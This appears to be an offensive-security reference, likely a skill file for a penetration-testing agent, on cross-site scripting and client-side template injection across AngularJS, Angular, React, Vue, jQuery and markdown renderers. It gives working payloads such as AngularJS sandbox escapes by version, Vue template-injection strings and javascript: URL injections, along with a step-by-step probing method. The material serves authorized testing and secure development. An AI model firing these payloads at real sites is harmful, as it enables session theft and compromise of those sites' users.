# Framework-Specific XSS & Client-Side Template Injection (CSTI)

Modern frameworks auto-escape by default, which *shifts* XSS to specific escape hatches
and to **template injection**. Know each framework's safe-by-default behavior and its
documented danger points.

---

## AngularJS (1.x) — CSTI ★

AngularJS evaluates `{{ expression }}` in any DOM region it compiles (`ng-app` scope).
If user input lands inside an Angular-controlled region — *even HTML-encoded* — the
expression runs. This is the highest-value CSTI because so many legacy apps still ship
AngularJS, and it's a prime **CSP bypass** (the script is AngularJS itself, already
allowlisted).

- Detection: inject `{{7*7}}` → renders `49` → Angular CSTI.
- Sandbox was removed in 1.6; for ≥1.6 you execute directly:
```
{{constructor.constructor('alert(1)')()}}
```
- Sandbox escapes by version (pre-1.6) — pick the one matching the detected version:
```
{{[].pop.constructor('alert(1)')()}}
{{a='constructor';b={};a.sub.call.call(b[a].getOwnPropertyDescriptor(b[a].getPrototypeOf(a.sub),a).value,0,'alert(1)')()}}
{{'a'.constructor.prototype.charAt=[].join;$eval('x=alert(1)');}}
{{toString.constructor.prototype.toString=toString.constructor.prototype.call;["a","alert(1)"].sort(toString.constructor)}}
```
- `ng-csp` mode and older versions change available gadgets — fingerprint the version
  (`angular.version.full` in console).

## Angular (2+) — Ivy/modern

Safe by default (contextual auto-escaping, DomSanitizer). Danger points:
- `[innerHTML]="userValue"` — sanitized, but `bypassSecurityTrustHtml`/`...Url`/
  `...ResourceUrl`/`...Script`/`...Style` disables it → XSS if fed user input.
- Server-side template building strings that include user input before Angular compiles.
- Template injection if the server concatenates user data into the Angular template
  source (rare but devastating — effectively SSTI producing CSTI).

## React

Safe by default (JSX escapes text). Danger points:
- `dangerouslySetInnerHTML={{__html: userValue}}` — raw HTML sink.
- `href`/`src` set to a `javascript:` URL from user input:
  `<a href={userUrl}>` with `userUrl = "javascript:alert(1)"` (React warns on newer
  versions but older allow it).
- Spreading user-controlled props: `<div {...userProps}>` can inject
  `dangerouslySetInnerHTML` or event handlers.
- Server-side rendering that injects user data into the HTML shell / `__INITIAL_STATE__`
  JSON without proper `<` escaping (`</script>` breakout, `03` §A7).
- `ReactDOMServer` + unescaped state → reflected into the bootstrap script.

## Vue.js — CSTI & sinks

- Mustache `{{ }}` is text-escaped, but **template injection** occurs if user input
  becomes part of the template (`v-html`, or a compiled template string):
```
{{constructor.constructor('alert(1)')()}}
{{_c.constructor('alert(1)')()}}         (Vue 2 render context)
```
- `v-html="userValue"` — raw HTML sink (like `innerHTML`).
- `:href="userUrl"` with a `javascript:` URL.
- Vue 3 runtime-compiler builds only: user input in template → RCE-in-browser.

## Other engines / CSTI quick test

Inject `{{7*7}}` / `${7*7}` / `<%= 7*7 %>` / `#{7*7}` and watch for `49`:
- **Handlebars** (if `{{{triple}}}` or helpers allow HTML).
- **Mustache/Twig-in-JS/Nunjucks (client).**
- **Pug/EJS client builds.**
- **AMP/Web Components** with unsafe bindings.
(If it renders server-side, that's **SSTI** — use the `ssti` skill; the injection test
is the same, the exploitation differs.)

## Template literals / tagged templates (vanilla)

Apps building DOM with template strings: user data in `` `<div>${user}</div>` `` passed
to `innerHTML` is an `innerHTML` sink. If the data reaches a `Function`/`eval`-style
templating, it's code execution (`03` §C/§D).

## jQuery (still everywhere)

- `$(userInput)` parses leading-`<` strings as HTML (older versions) → sink.
- `.html()`, `.append()`, `.before()`, `$.parseHTML`, `.add()`, `.wrap()`.
- `.attr('href', jsUrl)` / `.prop` with `javascript:`.
- `$.globalEval`, `$.getScript` from user URL.
- Historic selector-to-HTML bugs (CVE-laden pre-3.5) — fingerprint `$.fn.jquery`.

## Markdown / rich-text renderers

- Raw-HTML passthrough (`marked` with `sanitize:false`, `markdown-it` with
  `html:true`).
- `javascript:` link schemes: `[x](javascript:alert(1))`.
- Image title/alt attribute injection; reference-style link definitions.
- HTML-in-code-fence edge cases; autolink parsing quirks.

---

## Method for any framework

1. **Identify the framework + version** (globals, bundle names, `__NEXT_DATA__`,
   `ng-version`, `data-reactroot`, `data-v-` attrs).
2. **Find the escape hatches** listed above in the codebase/DOM.
3. **CSTI probe** (`{{7*7}}`) wherever user input lands inside a template region.
4. **Check URL/attribute sinks** for `javascript:` acceptance.
5. **Check SSR bootstrap JSON** for `</script>` / `<` breakouts.
6. Map to the framework's security docs for the exact sanitizer bypass surface.
